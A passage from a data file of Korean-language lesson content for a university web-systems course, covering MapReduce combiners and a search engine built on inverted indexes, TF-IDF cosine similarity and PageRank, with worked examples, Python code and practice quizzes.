      'Reducer 파이썬 스크립트 안에서 counts = {} 딕셔너리에 모든 키를 누적하는 실수: 입력이 이미 키순 정렬되어 있으므로 itertools.groupby()로 현재 키만 집계하고 바로 print해야 진정한 O(1) 메모리 스트리밍이 됩니다.',
      'Combine/Reduce에서 평균(Average)을 구할 때 Combiner가 바로 평균을 내도록 구현하는 실수: avg(avg(2, 4), avg(10)) = avg(3, 10) = 6.5 ≠ avg(2, 4, 10) = 5.33! 평균은 반드시 (합계, 개수) 쌍으로 집계해야 결합법칙이 성립합니다.',
    ],
    practiceTask:
      '수억 건의 웹 서버 로그(형식: "<URL>\\t<응답시간_ms>")가 주어졌을 때, 각 URL별 "평균 응답 시간"을 계산하는 MapReduce 파이프라인을 설계하세요. (1) Map의 출력 (key, value), (2) 네트워크 트래픽을 줄이기 위한 안전한 Combiner의 출력, (3) Reduce의 최종 출력 계산식을 작성하고, 왜 Combiner가 단순 평균값을 내보내면 틀리는지 설명하세요.',
    practiceHint:
      '평균은 결합법칙이 성립하지 않지만, (부분합 sum, 개수 count) 쌍의 원소별 덧셈 (s1+s2, c1+c2)은 결합·교환법칙이 완벽히 성립합니다.',
    practiceSolution:
      '1) Map: 각 로그 라인에서 (url, f"{latency},1") 출력. 2) Combiner: 같은 url에 대해 부분합과 개수를 더해 (url, f"{partial_sum},{partial_count}") 출력. 3) Reduce: 모든 매퍼/컴바이너에서 온 (sum_i, count_i)를 합산해 total_sum / total_count 를 계산하여 (url, avg_latency) 출력. 이유: 각 매퍼에 들어 있는 샘플 개수가 다르므로(가중치 불균형) 단순 평균의 평균을 구하면 수학적으로 오답이 나지만, (합, 개수) 쌍은 결합법칙을 만족하므로 Combiner 적용이 100% 정확하다.',
    quizzes: [
      {
        question: '분산 MapReduce 워커들이 파티션 번호를 결정할 때 Python 내장 hash(key) 대신 hashlib.md5(key)를 써야 하는 이유는?',
        options: [
          'hashlib.md5가 내장 hash()보다 CPU 연산 속도가 100배 빠르기 때문',
          'Python 3의 내장 hash()는 프로세스마다 랜덤 시드(PYTHONHASHSEED)가 달라져 서로 다른 워커가 같은 키를 다른 리듀서로 보낼 수 있기 때문',
          '내장 hash()는 문자열 타입을 지원하지 않기 때문',
          'md5를 쓰면 자동으로 알파벳순 정렬이 되기 때문',
        ],
        answerIndex: 1,
        explanation:
          '서로 다른 워커 프로세스에서 실행되는 매퍼들은 동일한 키에 대해 반드시 동일한 파티션 번호를 계산해야 합니다. Python 내장 hash()는 프로세스별로 무작위화되므로 결정적인 MD5 등을 사용해야 합니다.',
      },
      {
        question: '원래 Google MapReduce 논문(Map 출력이 워커의 로컬 디스크에 저장되는 구조)에서 워커 W가 Map 단계 도중 크래시했을 때 매니저의 올바른 복구 동작은?',
        options: [
          'W가 현재 실행 중이던 Map 태스크만 재실행하면 된다',
          'W가 현재 실행 중이던 Map 태스크뿐만 아니라 W가 과거에 이미 완료했던 Map 태스크도 모두 재실행해야 한다',
          '이미 완료된 Reduce 태스크까지 모두 처음부터 다시 실행해야 한다',
          '전체 Job을 실패 처리하고 사용자에게 에러를 반환한다',
        ],
        answerIndex: 1,
        explanation:
          '원 논문에서는 Map 출력이 워커의 로컬 디스크에 저장되므로 워커가 죽으면 과거에 그 워커가 완료한 Map 출력에도 리듀서가 접근할 수 없습니다. (반면 완료된 Reduce 출력은 분산 파일시스템 GFS에 저장되므로 재실행 불필요)',
      },
      {
        question: 'MapReduce에서 Combiner를 안전하게 적용할 수 없는 연산은? (단, 입력과 출력 형식이 동일한 순수 연산만 적용한다고 가정)',
        options: [
          '키별 합계 (Sum)',
          '키별 최댓값 (Max)',
          '키별 중앙값 (Median)',
          '키별 최솟값 (Min)',
        ],
        answerIndex: 2,
        explanation:
          'Combiner가 최종 결과를 바꾸지 않으려면 연산이 결합법칙과 교환법칙을 만족해야 합니다. Sum, Max, Min은 이를 만족하지만 Median(중앙값)이나 단순 Mean(평균)은 부분 집단의 결과만으로 전체 결과를 복원할 수 없습니다.',
      },
      {
        question: 'MapReduce에서 단 하나의 Map 태스크가 완료되지 않았을 때 Reduce 단계의 실행을 시작할 수 없는(Barrier가 필요한) 근본 이유는?',
        options: [
          '네트워크 포트가 Map과 Reduce에서 충돌하기 때문',
          '아직 끝나지 않은 그 Map 태스크가 모든 키(모든 Reduce 파티션)에 해당하는 데이터를 출력할 수 있기 때문',
          'Reduce가 Map의 입력 파일을 덮어쓰기 때문',
          'heapq.merge가 2개 이상의 파일을 동시에 열 수 없기 때문',
        ],
        answerIndex: 1,
        explanation:
          '모든 입력 레코드가 어느 키를 포함할지 사전에 알 수 없으므로, 마지막 Map 태스크가 끝나기 전에는 어떤 Reduce 파티션도 자신의 키 데이터가 모두 모였다고 보장할 수 없습니다.',
      },
    ],
    resources: [
      {
        label: 'Google MapReduce 원 논문 (Dean & Ghemawat, OSDI 2004)',
        url: 'https://research.google/pubs/mapreduce-simplified-data-processing-on-large-clusters/',
        type: 'book',
      },
      {
        label: 'UMich EECS 485 공식 코스 웹사이트 (P4 MapReduce 스펙)',
        url: 'https://eecs485.org/',
        type: 'doc',
      },
      {
        label: 'Python 공식 문서 — heapq & itertools (한국어)',
        url: 'https://docs.python.org/ko/3/library/heapq.html',
        type: 'doc',
      },
    ],
  },

  'um-485-5': {
    summary:
      '구글 같은 현대 웹 검색 엔진은 수십억 개의 웹 문서를 매번 처음부터 스캔하지 않고, 오프라인으로 미리 구축한 역색인(Inverted Index)과 링크 그래프 분석을 결합해 밀리초(ms) 단위로 가장 관련성 높고 권위 있는 문서를 찾아냅니다. UMich EECS 485의 최종 프로젝트 P5(Search Engine)에서는 P4 MapReduce 파이프라인으로 위키피디아 문서를 색인화해 TF-IDF 코사인 유사도를 계산하는 분산 Index Server를 구축하고, 이를 오프라인으로 계산한 PageRank 점수와 가중 합산해 실시간 검색 결과를 제공하는 Search Server를 완성합니다.',
    sections: [
      {
        heading: '1. 역색인(Inverted Index) 구조와 분산 분할(Sharding)',
        body: [
          '일반적인 정방향 색인(Forward Index)은 문서 ID → 포함된 단어 목록 구조입니다. 이 구조로 "michigan football"을 검색하려면 전체 문서 N개를 일일이 열어 스캔해야 하므로 O(N) 시간이 걸려 웹 규모에서는 불가능합니다. 역색인(Inverted Index)은 이를 뒤집어 단어(Term) → 해당 단어가 등장하는 문서 목록(Postings List)으로 매핑합니다. 각 포스팅 항목에는 (doc_id, tf, 정규화 인자 등)이 저장됩니다.',
          '텍스트를 색인하기 전에는 반드시 쿼리와 문서에 동일한 전처리(Text Cleaning) 파이프라인을 적용해야 합니다: 대소문자 통일(casefold/lower), 특수문자 제거(정규식 [^a-zA-Z0-9 ]+), 공백 기준 토큰화(Tokenization), 그리고 "the, is, of"처럼 정보량이 적고 거의 모든 문서에 나오는 불용어(Stopwords) 제거입니다. EECS 485 P5에서는 멀티 워드 쿼리가 들어오면 모든 쿼리 단어가 동시에 포함된 문서(Boolean AND, 즉 각 단어의 포스팅 리스트 교집합)만 후보로 추린 뒤 점수를 매깁니다.',
          '단일 서버의 메모리에 역색인이 다 들어가지 않을 때는 색인을 여러 Index Server로 분할(Sharding)합니다. 크게 Term-based Partitioning(단어 알파벳/해시로 분할)과 Document-based Partitioning(doc_id % num_servers로 문서 단위 분할)이 있습니다. EECS 485 P5와 실제 구글 검색은 Document-based Sharding을 채택합니다: 쿼리가 오면 Search Server가 모든 Index Server(예: 3대)에 병렬로 쿼리를 뿌리고(Scatter), 각 서버가 자신의 문서 범위에서 상위 k개 결과를 반환하면 이를 합쳐 정렬(Gather)합니다. 이 방식은 특정 인기 단어에 트래픽이 몰리는 핫스팟 문제를 막고 한 서버가 죽어도 나머지 문서 검색이 계속 동작하는 내결함성이 뛰어납니다.',
        ],
        bullets: [
          '역색인 형식 (P5 예시): <term> <idf> <doc_id_1> <tf_1> <norm_1> <doc_id_2> <tf_2> <norm_2> ...',
          '전처리 일관성 원칙: 색인 시점(MapReduce)과 검색 시점(Index Server)의 소문자화·기호 제거·불용어 필터가 100% 동일해야 매칭 누락 방지',
          'Document-based Sharding (doc_id % 3): Scatter-Gather 병렬 검색, 로드 밸런싱 우수, 단일 서버 장애 시 부분 결과 유지',
          'EECS 485 P5 MapReduce 체인: Job 0(총 문서 수 N 계산) → Job 1(단어별 문서 빈도·TF·IDF 및 문서 벡터 크기 norm 계산) → Job 2(doc_id % 3 기준 최종 세그먼트 파일 생성)',
        ],
      },
      {
        heading: '2. 벡터 공간 모델, TF-IDF 가중치와 코사인 유사도',
        body: [
          '문서가 쿼리의 단어를 포함하고 있다는 사실만으로는 어떤 문서가 더 좋은지 순위를 매길 수 없습니다. 벡터 공간 모델(Vector Space Model)은 각 문서와 쿼리를 어휘 사전 크기의 고차원 벡터로 표현하고, 두 벡터가 이루는 각도의 코사인 값(Cosine Similarity)으로 텍스트 관련성을 측정합니다.',
          '각 단어 차원의 가중치는 TF-IDF(Term Frequency - Inverse Document Frequency)로 계산합니다. TF(t, d)는 문서 d에서 단어 t가 등장한 횟수로 문서 내 중요도를 나타냅니다. IDF(t) = log10(N / n_t)는 전체 문서 수 N 중 단어 t가 등장한 문서 수 n_t의 역수에 로그를 취한 값입니다. 모든 문서에 흔하게 나오는 단어(n_t ≈ N)는 IDF가 0에 가까워 가중치가 낮아지고, 소수의 문서에만 등장하는 희귀 전문 용어(n_t가 작음)는 IDF가 높아 검색 순위에 결정적인 영향을 미칩니다.',
          '문서 길이가 길수록 단어가 많이 나와 단순 내적(Dot Product)이 유리해지는 편향을 없애기 위해, 두 벡터를 각각의 L2 노름(유클리드 길이)으로 나누는 코사인 유사도를 사용합니다: cos(q, d) = (q · d) / (||q|| · ||d||). 여기서 ||d|| = sqrt(sum over all terms t in d of (tf(t, d) * idf(t))^2) 은 문서의 "모든 단어"에 대한 제곱합의 제곱근이므로, 쿼리에 없는 단어까지 포함해 오프라인 색인 단계에서 미리 계산해 역색인에 저장해 두어야 합니다!',
        ],
        bullets: [
          'IDF 공식 (EECS 485 P5): idf(t) = log10(N / n_t), 여기서 N = 전체 문서 수, n_t = 단어 t를 포함한 문서 수',
          '가중치 벡터 원소: w(t, d) = tf(t, d) × idf(t) / 쿼리도 동일하게 w(t, q) = tf(t, q) × idf(t)',
          '코사인 유사도: sim(q, d) = sum_{t in q ∩ d} [w(t, q) · w(t, d)] / (||q|| · ||d||), 범위는 [0, 1]',
          '주의: ||d||는 쿼리와 겹치는 단어만의 노름이 아니라 문서 d 전체 단어의 TF-IDF 제곱합 제곱근이므로 반드시 색인 빌드 시 미리 계산해 저장',
        ],
      },
      {
        heading: '3. PageRank: 링크 그래프 기반 권위도(Authority) 계산',
        body: [
          'TF-IDF만 쓰면 스팸 페이지가 "michigan"을 수천 번 도배(Keyword Stuffing)해 상위 노출을 조작할 수 있습니다. 래리 페이지와 세르게이 브린이 고안한 PageRank는 텍스트 내용이 아니라 웹의 하이퍼링크 구조를 투표로 해석합니다: "많은 페이지가 링크하는 페이지가 중요하며, 특히 이미 중요한 페이지가 링크해 주는 페이지가 훨씬 더 중요하다."',
          '수학적으로 PageRank는 웹 그래프 위를 무작위로 클릭하며 돌아다니는 랜덤 서퍼(Random Surfer)의 정상 상태 확률 분포(Stationary Distribution of a Markov Chain)입니다. 서퍼는 확률 d(Damping Factor, 보통 0.85)로 현재 페이지의 아웃링크 중 하나를 균등 확률로 따라가고, 확률 (1 - d) = 0.15로 전체 N개 페이지 중 무작위 페이지로 순간이동(Teleport)합니다. 순간이동 항 (1 - d) / N 덕분에 사이클에 갇히는 스파이더 트랩(Spider Trap)을 탈출하고, 모든 노드에서 모든 노드로 도달 가능한 에르고딕(Ergodic) 마르코프 체인이 되어 유일한 수렴 해가 보장됩니다.',
          '실제 그래프에서 반드시 처리해야 하는 경계 사례는 아웃링크가 하나도 없는 막다른 노드(Dangling Node / Sink, out-degree = 0)입니다. 싱크 노드에 들어온 확률 질량을 그대로 버리면 반복할수록 전체 PageRank 합이 1보다 작아지며 0으로 사라집니다. 정석 처리는 싱크 노드에 도달한 서퍼가 다음 스텝에 전체 N개 페이지 중 임의의 곳으로 균등하게 점프(각 노드에 d × PR(sink) / N 씩 분배)하도록 모델링하는 것입니다. 모든 노드를 1/N으로 초기화한 뒤 거듭제곱 반복(Power Iteration)을 수행해 L1 변화량 sum |PR^(k+1)(u) - PR^(k)(u)| < epsilon(예: 10^-6)이 되면 종료합니다.',
        ],
        bullets: [
          'PageRank 기본 점화식: PR(u) = (1 - d) / N + d × sum_{v → u} (PR(v) / L(v)), 여기서 L(v)는 노드 v의 아웃링크 개수',
          'Dangling Node(싱크) 보정: 싱크 집합 S에 대해 매 반복마다 d × sum_{s in S} (PR(s) / N) 을 모든 노드에 균등 가산하여 sum PR(u) = 1.0 보존',
          '확률적 해석: PR(u)는 무한히 오래 웹을 서핑할 때 임의의 시점에 페이지 u에 머물러 있을 확률 (모든 노드의 합 = 1)',
          'Query-Independent 특성: PageRank는 사용자 검색어와 무관한 문서 자체의 정적 권위도이므로 오프라인에서 1회 미리 계산해 테이블로 저장',
        ],
      },
      {
        heading: '4. 최종 랭킹 결합과 검색 품질 평가 (Precision & Recall)',
        body: [
          '실시간 검색 시 EECS 485 P5 Search Server는 사용자 쿼리(q)와 가중치 슬라이더(w ∈ [0, 1])를 받아, 텍스트 관련성(Query-Dependent)인 TF-IDF 코사인 유사도와 문서 권위도(Query-Independent)인 PageRank를 선형 결합합니다: score(d, q) = w × PageRank(d) + (1 - w) × TF-IDF(d, q). 가중치 w=0이면 순수 텍스트 일치도만 보고, w=1이면 쿼리 단어를 포함한 문서 중 PageRank가 가장 높은 권위 문서를 최상단에 띄웁니다.',
          '검색 엔진의 성능은 정확도(Accuracy)로 평가하면 안 됩니다. 전체 100만 문서 중 관련 문서가 10개뿐일 때 검색 엔진이 아무것도 반환하지 않아도 정확도는 99.999%가 되기 때문입니다. 대신 정보 검색(IR)에서는 정밀도(Precision = 반환된 문서 중 실제 관련 문서 비율)와 재현율(Recall = 전체 관련 문서 중 검색 엔진이 찾아낸 비율), 그리고 이들의 조화평균인 F1-score를 사용합니다. 일반적으로 검색 결과 개수를 늘리면 Recall은 올라가지만 Precision은 떨어지는 트레이드오프가 발생합니다.',
        ],
        bullets: [
          'P5 최종 스코어 공식: score(q, d) = w × PageRank(d) + (1 - w) × cosine_tfidf(q, d)',
          'Precision(정밀도) = TP / (TP + FP) ("내가 내놓은 결과 중 진짜 정답 비율")',
          'Recall(재현율) = TP / (TP + FN) ("세상의 전체 정답 중 내가 찾아낸 비율")',
          'Search Server 병렬화: 3개의 Index Server에 요청을 보낼 때 순차 호출하면 지연시간이 3배 → threading으로 동시 요청(Scatter-Gather)해 응답 시간 단축',
        ],
      },
    ],
    comparisonTable: {
      title: '검색 엔진 핵심 요소 비교: TF-IDF 코사인 유사도 vs PageRank',
      headers: ['비교 항목', 'TF-IDF 코사인 유사도', 'PageRank'],
      rows: [
        [
          '측정 대상',
          '쿼리와 문서 간의 텍스트 내용 관련성 (Relevance)',
          '웹 링크 그래프에서의 문서 권위도·인기도 (Authority)',
        ],
        [
          '쿼리 의존성',
          'Query-Dependent (매 검색어마다 동적 계산)',
          'Query-Independent (오프라인 사전 계산, 정적 값)',
        ],
        [
          '주요 입력 데이터',
          '역색인(단어별 IDF, 문서별 TF, 문서 L2 노름)',
          '웹 방향 그래프 (인링크/아웃링크 인접 리스트)',
        ],
        [
          '취약점 / 한계',
          '동의어 미매칭, 키워드 스터핑(도배) 취약',
          '주제 관련성 무시, 링크 팜(Link Farm) 조작 시도',
        ],
        [
          'EECS 485 P5 역할',
          'Index Server가 실시간 계산해 Search Server로 반환',
          '오프라인 계산 파일 로드 후 w×PR + (1-w)×TF-IDF로 결합',
        ],
      ],
    },
    workedExamples: [
      {
        title: '예제 1: 3개 문서 코퍼스의 TF-IDF 및 코사인 유사도 완주 계산',
        problem:
          '전체 문서 N=3개가 d1="michigan football", d2="michigan wolverines football", d3="wolverines basketball" 이다. 쿼리 q="michigan football" 에 대해 EECS 485 P5 공식(idf = log10(N / n_t))으로 d1과 d2의 TF-IDF 코사인 유사도를 구하고, w=0.5일 때 PR(d1)=0.2, PR(d2)=0.6 이라면 최종 순위가 어떻게 되는지 계산하라.',
        steps: [
          '1단계 (IDF 계산): michigan(d1, d2 → n=2), football(d1, d2 → n=2), wolverines(d2, d3 → n=2)는 모두 idf = log10(3/2) ≈ 0.1761. basketball(d3 → n=1)은 idf = log10(3/1) ≈ 0.4771.',
          '2단계 (Boolean AND 후보 필터링): 쿼리 단어 "michigan"과 "football"을 모두 포함하는 문서는 d1과 d2이다 (d3는 후보 제외).',
          '3단계 (벡터와 L2 노름 계산): q = [0.1761, 0.1761] 이므로 ||q|| = sqrt(2) × 0.1761 ≈ 0.2490. d1 = [0.1761, 0.1761] 이므로 ||d1|| = sqrt(2) × 0.1761 ≈ 0.2490. d2 = [0.1761, 0.1761, 0.1761] (wolverines 포함!) 이므로 ||d2|| = sqrt(3) × 0.1761 ≈ 0.3050.',
          '4단계 (코사인 유사도): q·d1 = 2 × 0.1761² 이므로 cos(q, d1) = (2 × 0.1761²) / (sqrt(2)×0.1761 × sqrt(2)×0.1761) = 1.0000. q·d2 = 2 × 0.1761² 이므로 cos(q, d2) = 2 / sqrt(6) = sqrt(2/3) ≈ 0.8165.',
          '5단계 (PageRank 결합 스코어, w=0.5): score(d1) = 0.5×0.2 + 0.5×1.0000 = 0.6000. score(d2) = 0.5×0.6 + 0.5×0.8165 = 0.3000 + 0.4083 = 0.7083. 따라서 텍스트 일치도는 d1이 높지만 권위도까지 합산하면 d2가 1위가 된다!',
        ],
        answer:
          'cos(q, d1) = 1.0000, cos(q, d2) ≈ 0.8165이며, w=0.5로 PageRank를 결합하면 d2(0.7083)가 d1(0.6000)을 역전해 1위가 된다.',
      },
      {
        title: '예제 2: Dangling Node(싱크)가 포함된 3노드 그래프의 PageRank 2회 반복 계산',
        problem:
          '3개의 웹페이지 A, B, C가 있고 링크는 A→B, A→C, B→C 이다(C는 아웃링크가 없는 싱크 노드). d=0.85, 초기값 PR^(0) = [1/3, 1/3, 1/3] 일 때 싱크 재분배를 포함해 1회차 및 2회차 PageRank를 계산하라.',
        steps: [
          '1단계 (아웃링크 차수 파악): L(A) = 2 (B, C로 링크), L(B) = 1 (C로 링크), L(C) = 0 (싱크 노드). 순간이동 기본항은 (1 - 0.85) / 3 = 0.05.',
          '2단계 (1회차 싱크 재분배항): C가 싱크이므로 모든 노드에 d × PR^(0)(C) / N = 0.85 × (1/3) / 3 = 0.85 / 9 ≈ 0.0944 가 더해진다. 따라서 기본+싱크 합 = 0.05 + 0.0944 = 0.1444.',
          '3단계 (1회차 각 노드 계산): PR^(1)(A) = 0.1444 (인링크 없음). PR^(1)(B) = 0.1444 + 0.85 × (1/3)/2 = 0.1444 + 0.1417 = 0.2861. PR^(1)(C) = 0.1444 + 0.85 × ((1/3)/2 + (1/3)/1) = 0.1444 + 0.1417 + 0.2833 = 0.5694. (합검증: 0.1444 + 0.2861 + 0.5694 = 1.0000!)',
          '4단계 (2회차 싱크 재분배항): 새 싱크 점수 PR^(1)(C) = 0.5694 를 분배하면 0.85 × 0.5694 / 3 ≈ 0.1613. 기본+싱크 합 = 0.05 + 0.1613 = 0.2113.',
          '5단계 (2회차 각 노드 계산): PR^(2)(A) = 0.2113. PR^(2)(B) = 0.2113 + 0.85 × (0.1444 / 2) = 0.2727. PR^(2)(C) = 0.2113 + 0.85 × (0.1444/2 + 0.2861/1) = 0.5159. (합검증: 0.2113 + 0.2727 + 0.5159 = 1.0000!)',
        ],
        answer:
          '1회차: A=0.1444, B=0.2861, C=0.5694 / 2회차: A=0.2113, B=0.2727, C=0.5159. 모든 인링크가 모이는 C가 가장 높은 권위도를 가지며 싱크 재분배 덕분에 전체 합이 정확히 1.0으로 보존된다.',
      },
    ],
    codeExample: {
      title: 'EECS 485 P5 핵심: TF-IDF 코사인 유사도 검색 + Dangling-Safe PageRank 계산기 (Python)',
      language: 'python',
      code: `import math
from collections import Counter

def compute_pagerank(
    graph: dict[str, list[str]], d: float = 0.85, eps: float = 1e-6
) -> dict[str, float]:
    """싱크(Dangling Node) 재분배를 포함한 거듭제곱 반복(Power Iteration) PageRank."""
    nodes = list(graph.keys())
    n = len(nodes)
    pr = {u: 1.0 / n for u in nodes}
    inlinks: dict[str, list[str]] = {u: [] for u in nodes}
    for u, outs in graph.items():
        for v in outs:
            inlinks[v].append(u)

    while True:
        sink_mass = sum(pr[u] for u in nodes if len(graph[u]) == 0)
        base = (1.0 - d) / n + d * sink_mass / n
        next_pr = {}
        for u in nodes:
            rank_sum = sum(pr[v] / len(graph[v]) for v in inlinks[u])
            next_pr[u] = base + d * rank_sum
        diff = sum(abs(next_pr[u] - pr[u]) for u in nodes)
        pr = next_pr
        if diff < eps:
            return pr

def tfidf_search(
    query_terms: list[str],
    inv_index: dict[str, tuple[float, dict[int, tuple[int, float]]]],
    pageranks: dict[int, float],
    weight: float = 0.5,
) -> list[tuple[int, float]]:
    """역색인(term -> (idf, {doc_id: (tf, doc_norm)}))으로 AND 검색 + PageRank 결합."""
    q_counts = Counter(query_terms)
    if not q_counts or any(t not in inv_index for t in q_counts):
        return []
    # 1. 모든 쿼리 단어가 등장하는 문서들의 교집합(Boolean AND)
    candidate_docs = set.intersection(*(set(inv_index[t][1].keys()) for t in q_counts))
    # 2. 쿼리 벡터 가중치 및 L2 노름 계산
    q_weights = {t: tf * inv_index[t][0] for t, tf in q_counts.items()}
    q_norm = math.sqrt(sum(w * w for w in q_weights.values()))
    results = []
    for doc_id in candidate_docs:
        dot = sum(q_weights[t] * (inv_index[t][1][doc_id][0] * inv_index[t][0]) for t in q_counts)
        doc_norm = next(iter(inv_index[t][1][doc_id][1] for t in q_counts))
        cosine = dot / (q_norm * doc_norm) if q_norm > 0 and doc_norm > 0 else 0.0
        final_score = weight * pageranks.get(doc_id, 0.0) + (1.0 - weight) * cosine
        results.append((doc_id, final_score))
    return sorted(results, key=lambda x: (-x[1], x[0]))`,
      walkthrough: [
        'compute_pagerank()는 먼저 inlinks 인접 리스트를 구축하고, 매 반복마다 아웃링크가 0인 싱크 노드들의 합(sink_mass)을 d * sink_mass / n 으로 모든 노드에 균등 재분배합니다.',
        '수렴 조건은 L1 노름(sum |next_pr - pr| < eps)으로 확인하며, 새 딕셔너리 next_pr을 별도로 계산한 뒤 한 번에 교체(동기 업데이트)해야 순서 의존 오차가 생기지 않습니다.',
        'tfidf_search()는 set.intersection으로 모든 쿼리 단어를 포함하는 문서만 먼저 걸러내는 Boolean AND 필터링을 수행합니다.',
        'doc_norm은 오프라인 색인 단계에서 문서 전체 단어로 미리 계산해 저장해 둔 값을 그대로 꺼내 쓰므로 검색 시 문서 원문을 읽을 필요가 없습니다.',
        '최종 정렬 시 key=lambda x: (-x[1], x[0])로 점수 내림차순, 동점 시 doc_id 오름차순(EECS 485 P5 타이브레이커 규칙)을 보장합니다.',
      ],
    },
    pitfalls: [
      '코사인 유사도 분모의 문서 노름 ||d||을 계산할 때 "쿼리에 등장한 단어들만" 제곱합하는 치명적 실수: 반드시 문서 d에 존재하는 "모든(불용어 제외) 단어"의 (tf × idf)² 합에 루트를 씌워 오프라인으로 미리 저장해야 합니다.',
      'PageRank 구현 시 싱크 노드(Dangling Node) 처리를 빼먹거나, 같은 반복 루프 안에서 pr[u]를 제자리(In-place) 갱신하는 실수: 싱크를 방치하면 전체 합이 0으로 수렴하고, 제자리 갱신은 반복 중간 값이 어긋나 테스트 값과 불일치합니다.',
      '쿼리 텍스트 전처리에 불용어 제거·소문자화를 빼먹어 역색인과 매칭되지 않는 실수: 예를 들어 "The Michigan"을 검색할 때 "the"를 제거하지 않으면 역색인에 "the"가 없어 Boolean AND 교집합이 공집합([])이 됩니다.',
      'EECS 485 P5에서 점수가 동일한 문서들의 타이브레이커 정렬 기준(doc_id 오름차순)을 놓치거나, 가중치 w=0일 때 PageRank와 TF-IDF의 계수(w vs 1-w)를 반대로 곱하는 실수.',
    ],
    practiceTask:
      '4개의 페이지 A, B, C, D로 이루어진 웹 그래프에서 A→B, B→A(서로만 링크하는 2노드 스파이더 트랩), C→A, C→D, D→C 링크가 존재합니다. (1) 만약 Damping Factor d=1.0(순간이동 없음)으로 PageRank를 무한히 반복하면 A, B, C, D의 점수가 어디로 수렴하는지 직관적으로 설명하고, (2) d=0.85를 도입하면 이 문제가 어떻게 해결되는지 서술하세요.',
    practiceHint:
      'C에서 A로 한 번 넘어가면 A↔B 사이클에서는 밖으로 나가는 링크가 전혀 없습니다. 확률 질량이 빠져나올 수 없는 흡수 컴포넌트(Absorbing Component)를 떠올려 보세요.',
    practiceSolution:
      '1) d=1.0이면 랜덤 서퍼가 C→A 링크를 통해 {A, B} 집합에 한 번 진입하는 순간 밖으로 나가는 링크가 없으므로 영원히 A↔B만 왕복한다. 따라서 무한 반복 시 C와 D의 PageRank는 0으로 수렴하고 전체 확률 질량 1.0이 A=0.5, B=0.5로 독점되는 스파이더 트랩(Spider Trap) 문제가 발생한다. 2) d=0.85를 도입하면 매 스텝 15% 확률로 전체 4개 노드 중 어디로든 순간이동(Teleport)하므로 {A, B} 트랩을 탈출해 C와 D로 돌아올 수 있게 되고, 모든 노드가 양수(>0)의 합리적인 정상 상태 PageRank로 유일하게 수렴한다.',
    quizzes: [
      {
        question: 'TF-IDF 코사인 유사도 계산 시 분모에 들어가는 문서 벡터의 L2 노름 ||d||에 대한 설명으로 옳은 것은?',
        options: [
          '사용자 쿼리와 겹치는 단어들의 TF-IDF 제곱합의 제곱근이다',
          '문서 d에 포함된 모든 색인 단어들의 (tf × idf)² 합에 제곱근을 취한 값으로, 오프라인 색인 단계에서 미리 계산해 저장한다',
          '문서의 전체 글자 수(바이트 길이)이다',
          '항상 1.0으로 고정되어 있어 계산할 필요가 없다',
        ],
        answerIndex: 1,
        explanation:
          '코사인 유사도가 문서 길이에 따른 편향을 보정하려면 문서 벡터 전체의 크기 ||d||로 나누어야 합니다. 쿼리에 없는 단어도 ||d||에 포함되므로 색인 생성 시 미리 계산해 역색인에 저장합니다.',
      },
      {
        question: 'PageRank 알고리즘에서 Damping Factor d=0.85(즉, 15% 확률의 무작위 순간이동)를 도입하는 가장 핵심적인 수학적·실용적 이유는?',
        options: [
          '역색인의 메모리 사용량을 15% 줄이기 위해',
          '스파이더 트랩(빠져나올 수 없는 사이클) 문제를 해결하고 마르코프 체인이 유일한 정상 분포로 수렴하도록 보장하기 위해',
          '불용어(Stopwords)의 IDF 값을 0으로 만들기 위해',
          '검색 서버가 인덱스 서버에 TCP 대신 UDP로 통신하기 위해',
        ],
        answerIndex: 1,
        explanation:
          'Teleportation 항 (1-d)/N은 그래프를 강연결·비주기적(에르고딕) 마르코프 체인으로 만들어 스파이더 트랩에 확률이 갇히는 현상을 막고 유일한 수렴 해를 보장합니다.',
      },
      {
        question: '전체 코퍼스에 10,000개의 문서가 있을 때, 단어 "algorithm"은 100개 문서에 등장하고 단어 "the"는 10,000개 문서 모두에 등장한다. idf(t) = log10(N / n_t) 공식에 따른 두 단어의 IDF 값은?',
        options: [
          'idf("algorithm") = 2.0, idf("the") = 0.0',
          'idf("algorithm") = 0.01, idf("the") = 1.0',
          'idf("algorithm") = 100.0, idf("the") = 1.0',
          'idf("algorithm") = 4.0, idf("the") = 2.0',
        ],
        answerIndex: 0,
        explanation:
          'idf("algorithm") = log10(10000 / 100) = log10(100) = 2.0 이며, 모든 문서에 등장하는 "the"는 log10(10000 / 10000) = log10(1) = 0.0 이 되어 변별력이 없음을 정확히 반영합니다.',
      },
      {
        question: '검색 엔진이 20개의 문서를 반환했고 그중 15개가 실제 관련 문서였다. 한편 전체 데이터베이스에는 실제 관련 문서가 총 50개 존재한다. 이 검색 결과의 Precision과 Recall은?',
        options: [
          'Precision = 0.30, Recall = 0.75',
          'Precision = 0.75, Recall = 0.30',
          'Precision = 0.75, Recall = 0.75',
          'Precision = 0.40, Recall = 0.30',
        ],
        answerIndex: 1,
        explanation:
          'Precision = TP / (TP + FP) = 15 / 20 = 0.75(반환된 20개 중 15개가 정답), Recall = TP / (TP + FN) = 15 / 50 = 0.30(전체 정답 50개 중 15개를 찾아냄)입니다.',
      },
    ],
    resources: [
      {
        label: 'UMich EECS 485 공식 코스 웹사이트 (P5 Search Engine 스펙)',
        url: 'https://eecs485.org/',
        type: 'doc',
      },
      {
        label: 'Stanford NLP — Introduction to Information Retrieval (무료 온라인 교재)',
        url: 'https://nlp.stanford.edu/IR-book/',
        type: 'book',
      },
      {
        label: 'Google PageRank 원 논문 (Brin & Page, 1998)',
        url: 'http://infolab.stanford.edu/~backrub/google.html',
        type: 'book',
      },
    ],
  },
};
